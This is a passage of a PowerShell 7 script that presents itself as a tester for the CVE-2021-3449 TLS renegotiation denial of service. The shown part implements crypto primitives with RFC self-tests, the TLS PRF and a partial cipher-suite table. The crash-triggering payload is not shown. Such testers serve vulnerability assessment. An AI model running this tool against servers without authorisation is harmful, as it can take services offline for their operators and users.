#!/usr/bin/env pwsh
# riptl - CVE-2021-3449 (TLS 1.2 ClientHello renegotiation DoS) tester.
# Pure PowerShell 7 implementation: the TLS 1.2 client stack runs on raw
# TCP with .NET crypto primitives; X25519 / ChaCha20 / Poly1305 are
# implemented in-script on System.Numerics.BigInteger because .NET does
# not expose them.
#
# Usage:  ./riplt.ps1 -host <host:port> [-sni <servername>]
#         ./riplt.ps1 -SelfTest          (crypto vector self-tests)
#
# All output goes to stderr; exit code 1 only when the initial connection
# or handshake fails.

# Requires PowerShell 7+ (pwsh on Windows). Windows PowerShell 5.1 lacks the
# .NET Core APIs this script uses (AesGcm, modern ECC exports).
if ($PSVersionTable.PSVersion.Major -lt 7 -or $PSVersionTable.PSEdition -eq 'Desktop') {
    [Console]::Error.WriteLine('riptl: this script requires PowerShell 7+ (pwsh).')
    [Console]::Error.WriteLine('  Windows PowerShell 5.1 is not supported (missing AesGcm / modern ECC).')
    [Console]::Error.WriteLine('  Install: winget install Microsoft.PowerShell')
    [Console]::Error.WriteLine('  Run:     pwsh -ExecutionPolicy Bypass -File .\riptl.ps1 -host <host:port>')
    exit 1
}

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# ---------------------------------------------------------------- byte helpers

function ConvertTo-HexString([byte[]]$Bytes) {
    ($Bytes | ForEach-Object { $_.ToString('x2') }) -join ''
}

function ConvertFrom-HexString([string]$Hex) {
    $b = [byte[]]::new($Hex.Length / 2)
    for ($i = 0; $i -lt $b.Length; $i++) {
        $b[$i] = [Convert]::ToByte($Hex.Substring($i * 2, 2), 16)
    }
    , $b
}

function Get-BytesBE([bigint]$Value, [int]$Length) {
    # unsigned big-endian representation padded/truncated to $Length
    $le = $Value.ToByteArray()             # signed little-endian
    $be = [byte[]]::new($Length)
    $n = [Math]::Min($le.Length, $Length)
    for ($i = 0; $i -lt $n; $i++) { $be[$Length - 1 - $i] = $le[$i] }
    , $be
}

function Get-BigIntFromBE([byte[]]$Be) {
    $rev = [byte[]]::new($Be.Length)
    for ($i = 0; $i -lt $Be.Length; $i++) { $rev[$i] = $Be[$Be.Length - 1 - $i] }
    $le = [byte[]]::new($rev.Length + 1)   # prepend 0x00 -> unsigned
    $rev.CopyTo($le, 0)
    [System.Numerics.BigInteger]::new($le)
}

function Get-BigIntFromLE([byte[]]$Le) {
    # PowerShell variables are case-insensitive: do not reuse $le here
    $buf = [byte[]]::new($Le.Length + 1)   # prepend 0x00 -> unsigned
    $Le.CopyTo($buf, 0)
    [System.Numerics.BigInteger]::new($buf)
}

function Get-RandomBytes([int]$Count) {
    $b = [byte[]]::new($Count)
    $rng = [System.Security.Cryptography.RandomNumberGenerator]::Create()
    try { $rng.GetBytes($b) } finally { $rng.Dispose() }
    , $b
}

function Join-ByteArrays {
    $total = 0
    foreach ($a in $args) { $total += $a.Length }
    $out = [byte[]]::new($total)
    $o = 0
    foreach ($a in $args) { [Array]::Copy($a, 0, $out, $o, $a.Length); $o += $a.Length }
    return $out
}

function Read-U16BE([byte[]]$B, [int]$Off) {
    ([uint16]$B[$Off] -shl 8) -bor [uint16]$B[$Off + 1]
}

function Read-U24BE([byte[]]$B, [int]$Off) {
    ([int]$B[$Off] -shl 16) -bor ([int]$B[$Off + 1] -shl 8) -bor [int]$B[$Off + 2]
}

function Add-U16BE([System.Collections.Generic.List[byte]]$List, [uint16]$V) {
    $List.Add([byte]($V -shr 8)); $List.Add([byte]($V -band 0xff))
}

function Add-U24BE([System.Collections.Generic.List[byte]]$List, [int]$V) {
    $List.Add([byte](($V -shr 16) -band 0xff))
    $List.Add([byte](($V -shr 8) -band 0xff))
    $List.Add([byte]($V -band 0xff))
}

# ------------------------------------------------------------------- X25519
# RFC 7748 Montgomery ladder on System.Numerics.BigInteger.

$script:X25519_P = [bigint]::Parse('57896044618658097711785492504343953926634992332820282019728792003956564819949') # 2^255-19
$script:X25519_A24 = [bigint]::Parse('121665')

function Invoke-X25519([byte[]]$Scalar, [byte[]]$UCoordinate) {
    # clamp scalar
    $k = [byte[]]::new(32)
    [Array]::Copy($Scalar, $k, 32)
    $k[0] = $k[0] -band 248
    $k[31] = $k[31] -band 127
    $k[31] = $k[31] -bor 64

    # decode u: mask top bit, little-endian
    $u = [byte[]]::new(32)
    [Array]::Copy($UCoordinate, $u, 32)
    $u[31] = $u[31] -band 127
    $x1 = Get-BigIntFromLE $u
    $x1 = $x1 % $script:X25519_P

    $x2 = [bigint]::One; $z2 = [bigint]::Zero
    $x3 = $x1; $z3 = [bigint]::One
    $swap = 0

    $kInt = Get-BigIntFromLE $k
    for ($t = 254; $t -ge 0; $t--) {
        $kt = [int](($kInt -shr $t) -band 1)
        $swap = $swap -bxor $kt
        if ($swap -eq 1) {
            $t1 = $x2; $x2 = $x3; $x3 = $t1
            $t1 = $z2; $z2 = $z3; $z3 = $t1
        }
        $swap = $kt

        $a = ($x2 + $z2) % $script:X25519_P
        $aa = ($a * $a) % $script:X25519_P
        $b = ($x2 - $z2 + $script:X25519_P) % $script:X25519_P
        $bb = ($b * $b) % $script:X25519_P
        $e = ($aa - $bb + $script:X25519_P) % $script:X25519_P
        $c = ($x3 + $z3) % $script:X25519_P
        $d = ($x3 - $z3 + $script:X25519_P) % $script:X25519_P
        $da = ($d * $a) % $script:X25519_P
        $cb = ($c * $b) % $script:X25519_P

        $x3 = ($da + $cb) % $script:X25519_P
        $x3 = ($x3 * $x3) % $script:X25519_P
        $z3 = ($da - $cb + $script:X25519_P) % $script:X25519_P
        $tProd = ($z3 * $z3) % $script:X25519_P
        $z3 = ($tProd * $x1) % $script:X25519_P
        $x2 = ($aa * $bb) % $script:X25519_P
        $z2 = ($e * ($aa + $script:X25519_A24 * $e)) % $script:X25519_P
    }
    if ($swap -eq 1) {
        $t1 = $x2; $x2 = $x3; $x3 = $t1
        $t1 = $z2; $z2 = $z3; $z3 = $t1
    }
    $res = ($x2 * ([bigint]::ModPow($z2, $script:X25519_P - 2, $script:X25519_P))) % $script:X25519_P
    , (Get-BytesLE $res 32)
}

function Get-BytesLE([bigint]$Value, [int]$Length) {
    $le = $Value.ToByteArray()
    $out = [byte[]]::new($Length)
    $n = [Math]::Min($le.Length, $Length)
    [Array]::Copy($le, $out, $n)
    , $out
}

# ------------------------------------------------------------------ NIST curves
# Affine point arithmetic on System.Numerics.BigInteger; used only for the
# ECDH shared secret (key generation uses .NET ECDiffieHellman).

$script:NIST_CURVES = @{}
foreach ($name in @('P-256', 'P-384', 'P-521')) {
    $curve = switch ($name) {
        'P-256' { [System.Security.Cryptography.ECCurve+NamedCurves]::nistP256 }
        'P-384' { [System.Security.Cryptography.ECCurve+NamedCurves]::nistP384 }
        'P-521' { [System.Security.Cryptography.ECCurve+NamedCurves]::nistP521 }
    }
    $ecdh = [System.Security.Cryptography.ECDiffieHellman]::Create($curve)
    try {
        $explicit = $ecdh.ExportExplicitParameters($false)
        $p = Get-BigIntFromBE $explicit.Curve.Prime
        $script:NIST_CURVES[$name] = @{
            p    = $p
            a    = (Get-BigIntFromBE $explicit.Curve.A) % $p
            b    = (Get-BigIntFromBE $explicit.Curve.B) % $p
            gx   = Get-BigIntFromBE $explicit.Curve.G.X
            gy   = Get-BigIntFromBE $explicit.Curve.G.Y
            n    = Get-BigIntFromBE $explicit.Curve.Order
            size = [int](($explicit.Curve.Prime.Length + 7) / 8)
        }
    }
    finally { $ecdh.Dispose() }
}

function Get-ECModInverse([bigint]$X, [bigint]$P) {
    [bigint]::ModPow($X, $P - 2, $P)
}

function Add-ECPoints($Curve, $P1, $P2) {
    if ($null -eq $P1) { return $P2 }
    if ($null -eq $P2) { return $P1 }
    $p = $Curve.p
    if ($P1.x -eq $P2.x) {
        if (($P1.y + $P2.y) % $p -eq 0) { return $null }   # point at infinity
        # doubling
        $num = (3 * $P1.x * $P1.x + $Curve.a) % $p
        $den = Get-ECModInverse ((2 * $P1.y) % $p) $p
        $s = ($num * $den) % $p
    }
    else {
        $num = ($P2.y - $P1.y + $p) % $p
        $den = Get-ECModInverse (($P2.x - $P1.x + $p) % $p) $p
        $s = ($num * $den) % $p
    }
    $x = ($s * $s - $P1.x - $P2.x + 2 * $p) % $p
    $y = ($s * ($P1.x - $x + $p) - $P1.y + $p) % $p
    , @{ x = $x; y = $y }
}

function Invoke-ECScalarMult($Curve, [bigint]$D, $Point) {
    # LSB-first double-and-add on the BigInteger scalar
    $result = $null
    $add = $Point
    $d = $D
    while ($d -gt 0) {
        if (($d -band 1) -eq 1) {
            $result = Add-ECPoints $Curve $result $add
        }
        $add = Add-ECPoints $Curve $add $add
        $d = $d -shr 1
    }
    $result
}

# ---------------------------------------------------------------- ChaCha20
# RFC 8439 block function; little-endian 32-bit words via BigInteger-safe
# explicit masking.

function Invoke-ChaCha20Block([byte[]]$Key, [uint32]$Counter, [byte[]]$Nonce) {
    function rotl([uint32]$V, [int]$N) {
        # NB: 0xffffffff parses as Int32 -1 in PowerShell; use the decimal mask
        [uint32]((([int64]$V -shl $N) -bor ([int64]$V -shr (32 - $N))) -band 4294967295)
    }
    $st = [uint32[]]::new(16)
    $st[0] = [uint32]0x61707865; $st[1] = [uint32]0x3320646e
    $st[2] = [uint32]0x79622d32; $st[3] = [uint32]0x6b206574
    for ($i = 0; $i -lt 8; $i++) {
        $st[4 + $i] = [BitConverter]::ToUInt32($Key, $i * 4)
    }
    $st[12] = $Counter
    for ($i = 0; $i -lt 3; $i++) {
        $st[13 + $i] = [BitConverter]::ToUInt32($Nonce, $i * 4)
    }

    $w = [uint32[]]::new(16)
    [Array]::Copy($st, $w, 16)

    function qr([uint32[]]$W, [int]$A, [int]$B, [int]$C, [int]$D) {
        $W[$A] = [uint32](($W[$A] + $W[$B]) -band 4294967295); $W[$D] = rotl ($W[$D] -bxor $W[$A]) 16
        $W[$C] = [uint32](($W[$C] + $W[$D]) -band 4294967295); $W[$B] = rotl ($W[$B] -bxor $W[$C]) 12
        $W[$A] = [uint32](($W[$A] + $W[$B]) -band 4294967295); $W[$D] = rotl ($W[$D] -bxor $W[$A]) 8
        $W[$C] = [uint32](($W[$C] + $W[$D]) -band 4294967295); $W[$B] = rotl ($W[$B] -bxor $W[$C]) 7
    }

    for ($i = 0; $i -lt 10; $i++) {
        qr $w 0 4 8 12; qr $w 1 5 9 13; qr $w 2 6 10 14; qr $w 3 7 11 15
        qr $w 0 5 10 15; qr $w 1 6 11 12; qr $w 2 7 8 13; qr $w 3 4 9 14
    }

    $out = [byte[]]::new(64)
    for ($i = 0; $i -lt 16; $i++) {
        $v = [uint32](($w[$i] + $st[$i]) -band 4294967295)
        [Array]::Copy([BitConverter]::GetBytes($v), 0, $out, $i * 4, 4)
    }
    , $out
}

function Invoke-ChaCha20Xor([byte[]]$Key, [uint32]$Counter, [byte[]]$Nonce, [byte[]]$Data) {
    $out = [byte[]]::new($Data.Length)
    $blocks = [Math]::Ceiling($Data.Length / 64)
    for ($bi = 0; $bi -lt $blocks; $bi++) {
        $ks = Invoke-ChaCha20Block $Key ([uint32]($Counter + $bi)) $Nonce
        $n = [Math]::Min(64, $Data.Length - $bi * 64)
        for ($i = 0; $i -lt $n; $i++) {
            $out[$bi * 64 + $i] = $Data[$bi * 64 + $i] -bxor $ks[$i]
        }
    }
    , $out
}

# ------------------------------------------------------------------ Poly1305

function Invoke-Poly1305([byte[]]$Key, [byte[]]$Msg) {
    $p = [bigint]::Parse('1361129467683753853853498429727072845819')   # 2^130-5
    # the RFC clamp mask is a NUMBER (big-endian notation), not a byte sequence
    $clamp = [bigint]::Parse('0ffffffc0ffffffc0ffffffc0fffffff', [System.Globalization.NumberStyles]::HexNumber)
    $rMask = (Get-BigIntFromLE $Key[0..15]) -band $clamp
    $s = Get-BigIntFromLE $Key[16..31]
    $r = $rMask

    $acc = [bigint]::Zero
    $off = 0
    while ($off -lt $Msg.Length) {
        $n = [Math]::Min(16, $Msg.Length - $off)
        $block = [byte[]]::new($n + 1)
        [Array]::Copy($Msg, $off, $block, 0, $n)
        $block[$n] = 1
        $num = Get-BigIntFromLE ($block[0..$n])
        $acc = (($acc + $num) * $r) % $p
        $off += 16
    }
    $acc = ($acc + $s) % ([bigint]::Parse('340282366920938463463374607431768211456'))  # 2^128
    , (Get-BytesLE $acc 16)
}

# --------------------------------------------- ChaCha20-Poly1305 AEAD (RFC 8439)

function Protect-ChachaAead([byte[]]$Key, [byte[]]$Nonce, [byte[]]$Aad, [byte[]]$Plain) {
    $polyKey = Invoke-ChaCha20Block $Key 0 $Nonce
    $ct = Invoke-ChaCha20Xor $Key 1 $Nonce $Plain

    $macData = [System.Collections.Generic.List[byte]]::new()
    $macData.AddRange([byte[]]$Aad)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    $macData.AddRange([byte[]]$ct)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    Add-U64LE $macData ([uint64]$Aad.Length)
    Add-U64LE $macData ([uint64]$Plain.Length)
    $tag = Invoke-Poly1305 $polyKey $macData.ToArray()

    , (Join-ByteArrays $ct $tag)
}

function Unprotect-ChachaAead([byte[]]$Key, [byte[]]$Nonce, [byte[]]$Aad, [byte[]]$CtAndTag) {
    $tag = $CtAndTag[($CtAndTag.Length - 16)..($CtAndTag.Length - 1)]
    $ct = $CtAndTag[0..($CtAndTag.Length - 17)]

    $polyKey = Invoke-ChaCha20Block $Key 0 $Nonce
    $macData = [System.Collections.Generic.List[byte]]::new()
    $macData.AddRange([byte[]]$Aad)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    $macData.AddRange([byte[]]$ct)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    Add-U64LE $macData ([uint64]$Aad.Length)
    Add-U64LE $macData ([uint64]$ct.Length)
    $expect = Invoke-Poly1305 $polyKey $macData.ToArray()
    for ($i = 0; $i -lt 16; $i++) {
        if ($expect[$i] -ne $tag[$i]) { return $null }
    }
    , (Invoke-ChaCha20Xor $Key 1 $Nonce $ct)
}

function Add-U64LE([System.Collections.Generic.List[byte]]$List, [uint64]$V) {
    $b = [BitConverter]::GetBytes($V)
    $List.AddRange($b)
}


# ------------------------------------------------------- AES-GCM (pure PS)
# .NET Framework (Windows PowerShell 5.1) has no AesGcm class; the GCM
# construction (NIST SP 800-38D) is implemented here on Aes-ECB counters and
# a BigInteger GHASH. Blocks are interpreted little-endian (byte 0 LSB =
# coefficient x^0), so multiplication is mod P(x) = x^128 + x^7 + x^2 + x + 1.

function Invoke-AesEcbBlock([byte[]]$Key, [byte[]]$Block) {
    $aes = [System.Security.Cryptography.Aes]::Create()
    try {
        $aes.Mode = [System.Security.Cryptography.CipherMode]::ECB
        $aes.Padding = [System.Security.Cryptography.PaddingMode]::None
        $aes.Key = $Key
        $aes.IV = [byte[]]::new(16)
        $enc = $aes.CreateEncryptor()
        return $enc.TransformFinalBlock([byte[]]$Block, 0, 16)
    }
    finally {
        $enc.Dispose()
        $aes.Dispose()
    }
}

function Invoke-GcmCtr([byte[]]$Key, [byte[]]$InitialCounter, [byte[]]$Data) {
    $out = [byte[]]::new($Data.Length)
    $aes = [System.Security.Cryptography.Aes]::Create()
    try {
        $aes.Mode = [System.Security.Cryptography.CipherMode]::ECB
        $aes.Padding = [System.Security.Cryptography.PaddingMode]::None
        $aes.Key = $Key
        $aes.IV = [byte[]]::new(16)
        $enc = $aes.CreateEncryptor()
        $blocks = [Math]::Ceiling($Data.Length / 16)
        for ($bi = 0; $bi -lt $blocks; $bi++) {
            $cb = [byte[]]$InitialCounter.Clone()
            # increment the last 4 bytes as a big-endian 32-bit counter
            $carry = [uint64]($bi + 1)
            for ($j = 15; $j -ge 12 -and $carry -gt 0; $j--) {
                $total = $cb[$j] + ($carry -band 0xff)
                $cb[$j] = [byte]($total -band 0xff)
                $carry = ($carry -shr 8) + [uint64]([Math]::Floor($total / 256))
            }
            if ($env:TLS_DEBUG -and $bi -eq 0) { [Console]::Error.WriteLine("DBG ctr: cb=$(ConvertTo-HexString $cb) key=$(ConvertTo-HexString $Key)") }
            $ks = $enc.TransformFinalBlock($cb, 0, 16)
            $n = [Math]::Min(16, $Data.Length - $bi * 16)
            for ($i = 0; $i -lt $n; $i++) {
                $out[$bi * 16 + $i] = $Data[$bi * 16 + $i] -bxor $ks[$i]
            }
        }
        return $out
    }
    finally { $enc.Dispose(); $aes.Dispose() }
}

function Invoke-GcmMult([bigint]$X, [bigint]$Y) {
    # GF(2^128) multiply, big-endian bit convention (NIST SP 800-38D):
    # R = 0xe1 << 120; iterate X MSB-first; V >>= 1 with reduction when
    # the shifted-out bit was 1.
    $r = [bigint]::Parse('e1000000000000000000000000000000', [System.Globalization.NumberStyles]::HexNumber)
    $z = [bigint]::Zero
    $v = $Y
    for ($i = 127; $i -ge 0; $i--) {
        if ((($X -shr $i) -band 1) -eq 1) { $z = $z -bxor $v }
        $lsb = $v -band 1
        $v = $v -shr 1
        if ($lsb -eq 1) { $v = $v -bxor $r }
    }
    return $z
}

function Invoke-GcmGhash([byte[]]$H, [byte[]]$Data) {
    # $Data must be a multiple of 16 bytes
    $hInt = Get-BigIntFromBE $H
    $y = [bigint]::Zero
    $blocks = [Math]::Floor($Data.Length / 16)
    for ($bi = 0; $bi -lt $blocks; $bi++) {
        $block = $Data[($bi * 16)..($bi * 16 + 15)]
        $xB = Get-BigIntFromBE $block
        $y = Invoke-GcmMult ($y -bxor $xB) $hInt
    }
    return (Get-BytesBE $y 16)
}

function Protect-AesGcm([byte[]]$Key, [byte[]]$Nonce, [byte[]]$Aad, [byte[]]$Plain) {
    # J0 = nonce(12) || 0001; encryption counters start at J0+1
    $j0 = Join-ByteArrays $Nonce ([byte[]]@(0, 0, 0, 1))
    $ct = Invoke-GcmCtr $Key $j0 $Plain

    $macData = [System.Collections.Generic.List[byte]]::new()
    $macData.AddRange([byte[]]$Aad)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    $macData.AddRange([byte[]]$ct)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    $aadBits = ([uint64]$Aad.Length) * 8
    $ctBits = ([uint64]$Plain.Length) * 8
    $macData.AddRange([BitConverter]::GetBytes([uint64]$aadBits))
    $macData.AddRange([BitConverter]::GetBytes([uint64]$ctBits))

    $h = Invoke-AesEcbBlock $Key ([byte[]]::new(16))
    $s = Invoke-GcmGhash $h $macData.ToArray()
    $encJ0 = Invoke-AesEcbBlock $Key $j0
    $tag = [byte[]]::new(16)
    for ($i = 0; $i -lt 16; $i++) { $tag[$i] = $s[$i] -bxor $encJ0[$i] }
    , (Join-ByteArrays $ct $tag)
}

function Unprotect-AesGcm([byte[]]$Key, [byte[]]$Nonce, [byte[]]$Aad, [byte[]]$CtAndTag) {
    $tag = $CtAndTag[($CtAndTag.Length - 16)..($CtAndTag.Length - 1)]
    $ct = $CtAndTag[0..($CtAndTag.Length - 17)]
    $j0 = Join-ByteArrays $Nonce ([byte[]]@(0, 0, 0, 1))
    $macData = [System.Collections.Generic.List[byte]]::new()
    $macData.AddRange([byte[]]$Aad)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    $macData.AddRange([byte[]]$ct)
    while ($macData.Count % 16 -ne 0) { $macData.Add(0) }
    $aadBits = ([uint64]$Aad.Length) * 8
    $ctBits = ([uint64]$ct.Length) * 8
    $macData.AddRange([BitConverter]::GetBytes([uint64]$aadBits))
    $macData.AddRange([BitConverter]::GetBytes([uint64]$ctBits))
    $h = Invoke-AesEcbBlock $Key ([byte[]]::new(16))
    $s = Invoke-GcmGhash $h $macData.ToArray()
    $encJ0 = Invoke-AesEcbBlock $Key $j0
    for ($i = 0; $i -lt 16; $i++) {
        if (($s[$i] -bxor $encJ0[$i]) -ne $tag[$i]) { return $null }
    }
    , (Invoke-GcmCtr $Key $j0 $ct)
}

function Invoke-GcmIncrementCounter([byte[]]$J0) {
    $icb = [byte[]]$J0.Clone()
    for ($j = 15; $j -ge 12; $j--) {
        if ($icb[$j] -eq 255) { $icb[$j] = 0; continue }
        $icb[$j] = $icb[$j] + 1
        break
    }
    return $icb
}

# ------------------------------------------------------------- crypto self-tests

function Invoke-SelfTest {
    $ok = $true

    # RFC 7748 section 5.2 test vector
    $scalar = ConvertFrom-HexString '77076d0a7318a57d3c16c17251b26645df4c2f87ebc0992ab177fba51db92c2a'
    $u = ConvertFrom-HexString 'de9edb7d7b7dc1b4d35b61c2ece435373f8343c85b78674dadfc7e146f882b4f'
    $expect = '4a5d9d5ba4ce2de1728e3bf480350f25e07e21c947d19e3376f09b3c1e161742'
    $got = ConvertTo-HexString (Invoke-X25519 $scalar $u)
    if ($got -ne $expect) { Write-Error "X25519 vector FAILED: $got"; $ok = $false }
    else { Write-Host 'X25519  RFC 7748 5.2   ok' }

    # RFC 8439 2.4.2 block function
    $key = ConvertFrom-HexString '000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f'
    $nonce = ConvertFrom-HexString '000000090000004a00000000'
    $block = Invoke-ChaCha20Block $key 1 $nonce
    $got = ConvertTo-HexString $block[0..15]
    if ($got -ne '10f1e7e4d13b5915500fdd1fa32071c4') { Write-Error "ChaCha20 block FAILED: $got"; $ok = $false }
    else { Write-Host 'ChaCha20 RFC 8439 2.4.2 ok' }

    # RFC 8439 2.5.2 Poly1305
    $key = ConvertFrom-HexString '85d6be7857556d337f4452fe42d506a80103808afb0db2fd4abff6af4149f51b'
    $msg = [System.Text.Encoding]::ASCII.GetBytes('Cryptographic Forum Research Group')
    $tag = ConvertTo-HexString (Invoke-Poly1305 $key $msg)
    if ($tag -ne 'a8061dc1305136c6c22b8baf0c0127a9') { Write-Error "Poly1305 FAILED: $tag"; $ok = $false }
    else { Write-Host 'Poly1305 RFC 8439 2.5.2 ok' }

    # RFC 8439 2.8.2 AEAD (IETF construction: 12-byte nonce, counter 0 =
    # Poly1305 key, counter 1.. = encryption keystream)
    $key = ConvertFrom-HexString '808182838485868788898a8b8c8d8e8f909192939495969798999a9b9c9d9e9f'
    $nonce = ConvertFrom-HexString '070000004041424344454647'
    $aad = ConvertFrom-HexString '50515253c0c1c2c3c4c5c6c7'
    $plain = [System.Text.Encoding]::ASCII.GetBytes('Ladies and Gentlemen of the class of ''99: If I could offer you only one tip for the future, sunscreen would be it.')
    $sealed = Protect-ChachaAead $key $nonce $aad $plain
    $got = ConvertTo-HexString $sealed[0..3]
    if ($got -ne 'd31a8d34') { Write-Error "ChaCha20Poly1305 seal FAILED: $got"; $ok = $false }
    else { Write-Host 'ChaCha20Poly1305 RFC 8439 2.8.2 ok' }
    $open = Unprotect-ChachaAead $key $nonce $aad $sealed
    $got = [System.Text.Encoding]::ASCII.GetString($open)
    if ($got -ne [System.Text.Encoding]::ASCII.GetString($plain)) { Write-Error 'ChaCha20Poly1305 open FAILED'; $ok = $false }
    else { Write-Host 'ChaCha20Poly1305 roundtrip ok' }

    # RFC 8439 2.8.2 tag
    $tag = ConvertTo-HexString $sealed[($sealed.Length - 16)..($sealed.Length - 1)]
    if ($tag -ne '1ae10b594f09e26a7e902ecbd0600691') { Write-Error "AEAD tag FAILED: $tag"; $ok = $false }
    else { Write-Host 'AEAD tag RFC 8439 2.8.2 ok' }

    # NIST AES-256-GCM test case 4 (via the pure-PS GCM)
    $gcmKey = ConvertFrom-HexString 'feffe9928665731c6d6a8f9467308308feffe9928665731c6d6a8f9467308308'
    $gcmIv = ConvertFrom-HexString 'cafebabefacedbaddecaf888'
    $gcmAad = ConvertFrom-HexString 'feedfacedeadbeeffeedfacedeadbeef'
    $gcmPlain = ConvertFrom-HexString 'd9313225f88406e5a55909c5aff5269a86a7a9531534f7da2e4c303d8a318a721c3c0c95956809532fcf0e2449a6b525b16aedf5aa0de657ba637b391aafd255'
    $sealed = Protect-AesGcm $gcmKey $gcmIv $gcmAad $gcmPlain
    $got = ConvertTo-HexString $sealed[0..3]
    if ($got -ne '522dc1f0') { Write-Error "AES-GCM seal FAILED: $got"; $ok = $false }
    else { Write-Host 'AES-GCM NIST TC4 ok' }
    $open = Unprotect-AesGcm $gcmKey $gcmIv $gcmAad $sealed
    $got = ConvertTo-HexString $open
    if ($got -ne (ConvertTo-HexString $gcmPlain)) { Write-Error 'AES-GCM open FAILED'; $ok = $false }
    else { Write-Host 'AES-GCM roundtrip ok' }

    # NIST P-256 scalar multiplication: G*2 known value (SEC1 uncompressed)
    $c = $script:NIST_CURVES['P-256']
    $g = @{ x = $c.gx; y = $c.gy }
    $q = Invoke-ECScalarMult $c ([bigint]::One + [bigint]::One) $g
    $qx = ConvertTo-HexString (Get-BytesBE $q.x 32)
    if ($qx -ne '7cf27b188d034f7e8a52380304b51ac3c08969e277f21b35a60b48fc47669978') {
        Write-Error "P-256 scalar mult FAILED: $qx"; $ok = $false
    }
    else { Write-Host 'NIST P-256 scalar mult ok' }

    if (-not $ok) { exit 1 }
    exit 0
}

# ---------------------------------------------------------------- PRF (TLS 1.2)

$script:MASTER_SECRET_LABEL = [System.Text.Encoding]::ASCII.GetBytes('master secret')
$script:KEY_EXPANSION_LABEL = [System.Text.Encoding]::ASCII.GetBytes('key expansion')
$script:CLIENT_FINISHED_LABEL = [System.Text.Encoding]::ASCII.GetBytes('client finished')
$script:SERVER_FINISHED_LABEL = [System.Text.Encoding]::ASCII.GetBytes('server finished')

function Get-PRFHash([string]$Alg) {
    switch ($Alg) {
        'MD5' { [System.Security.Cryptography.HMACMD5]::new() }
        'SHA1' { [System.Security.Cryptography.HMACSHA1]::new() }
        'SHA256' { [System.Security.Cryptography.HMACSHA256]::new() }
        'SHA384' { [System.Security.Cryptography.HMACSHA384]::new() }
        'SHA512' { [System.Security.Cryptography.HMACSHA512]::new() }
        default { throw "unknown hash $Alg" }
    }
}

# P_hash: result = T1 || T2 || ... where Ti = HMAC(secret, A(i) || label || seed)
function Invoke-PHash([byte[]]$Result, [byte[]]$Secret, [byte[]]$LabelAndSeed, [string]$Alg) {
    $h = Get-PRFHash $Alg
    $h.Key = $Secret
    $a = $h.ComputeHash($LabelAndSeed)
    $off = 0
    while ($off -lt $Result.Length) {
        $h.Initialize()
        $b = $h.ComputeHash((Join-ByteArrays $a $LabelAndSeed))
        $n = [Math]::Min($b.Length, $Result.Length - $off)
        [Array]::Copy($b, 0, $Result, $off, $n)
        $off += $b.Length
        $h.Initialize()
        $a = $h.ComputeHash($a)
    }
    $h.Dispose()
}

# TLS 1.0/1.1 PRF: MD5 over s1, SHA1 over s2, XOR
function Invoke-PRF10([byte[]]$Result, [byte[]]$Secret, [byte[]]$Label, [byte[]]$Seed) {
    $labelAndSeed = Join-ByteArrays $Label $Seed
    $split = [int]([Math]::Ceiling($Secret.Length / 2))
    $s1 = $Secret[0..($split - 1)]
    $s2 = $Secret[($Secret.Length - $split)..($Secret.Length - 1)]

    $r1 = [byte[]]::new($Result.Length)
    Invoke-PHash $r1 $s1 $labelAndSeed 'MD5'
    $r2 = [byte[]]::new($Result.Length)
    Invoke-PHash $r2 $s2 $labelAndSeed 'SHA1'
    for ($i = 0; $i -lt $Result.Length; $i++) { $Result[$i] = $r1[$i] -bxor $r2[$i] }
}

function Invoke-PRF12([byte[]]$Result, [byte[]]$Secret, [byte[]]$Label, [byte[]]$Seed, [string]$Alg) {
    Invoke-PHash $Result $Secret (Join-ByteArrays $Label $Seed) $Alg
}

function Get-PRFAlg([uint16]$Version, [bool]$Sha384) {
    if ($Version -ge 0x0303) { if ($Sha384) { 'SHA384' } else { 'SHA256' } }
    else { 'MD5+SHA1' }
}

function Invoke-PRF([byte[]]$Result, [uint16]$Version, [bool]$Sha384, [byte[]]$Secret, [byte[]]$Label, [byte[]]$Seed) {
    $alg = Get-PRFAlg $Version $Sha384
    if ($alg -eq 'MD5+SHA1') { Invoke-PRF10 $Result $Secret $Label $Seed }
    else { Invoke-PRF12 $Result $Secret $Label $Seed $alg }
}

# --------------------------------------------------------------- cipher suites

# Reference offer order; ChaCha20-Poly1305 and AES-GCM/AES-CBC/3DES bulk are
# all supported by the script.
$script:CIPHER_SUITES = @(
    @{ id = 0xcca8; key = 32; mac = 0; iv = 12; ka = 'ecdhe-rsa'; flags = 'ecdhe,tls12'; aead = 'chacha' },
    @{ id = 0xcca9; key = 32; mac = 0; iv = 12; ka = 'ecdhe-ecdsa'; flags = 'ecdhe,ecsign,tls12'; aead = 'chacha' },
    @{ id = 0xc02f; key = 16; mac = 0; iv = 4; ka = 'ecdhe-rsa'; flags = 'ecdhe,tls12'; aead = 'gcm' },
    @{ id = 0xc02b; key = 16; mac = 0; iv = 4; ka = 'ecdhe-ecdsa'; flags = 'ecdhe,ecsign,tls12'; aead = 'gcm' },
    @{ id = 0xc030; key = 32; mac = 0; iv = 4; ka = 'ecdhe-rsa'; flags = 'ecdhe,tls12,sha384'; aead = 'gcm' },
    @{ id = 0xc02c; key = 32; mac = 0; iv = 4; ka = 'ecdhe-ecdsa'; flags = 'ecdhe,ecsign,tls12,sha384'; aead = 'gcm' },
    @{ id = 0xc013; key = 16; mac = 20; iv = 16; ka = 'ecdhe-rsa'; flags = 'ecdhe'; bulk = 'aes' },
    @{ id = 0xc009; key = 16; mac = 20; iv = 16; ka = 'ecdhe-ecdsa'; flags = 'ecdhe,ecsign'; bulk = 'aes' },
    @{ id = 0xc014; key = 32; mac = 20; iv = 16; ka = 'ecdhe-rsa'; flags = 'ecdhe'; bulk = 'aes' },
    @{ id = 0xc00a; key = 32; mac = 20; iv = 16; ka = 'ecdhe-ecdsa'; flags = 'ecdhe,ecsign'; bulk = 'aes' },
    @{ id = 0x009c; key = 16; mac = 0; iv = 4; ka = 'rsa'; flags = 'tls12'; aead = 'gcm' },
    @{ id = 0x009d; key = 32; mac = 0; iv = 4; ka = 'rsa'; flags = 'tls12,sha384'; aead = 'gcm' },
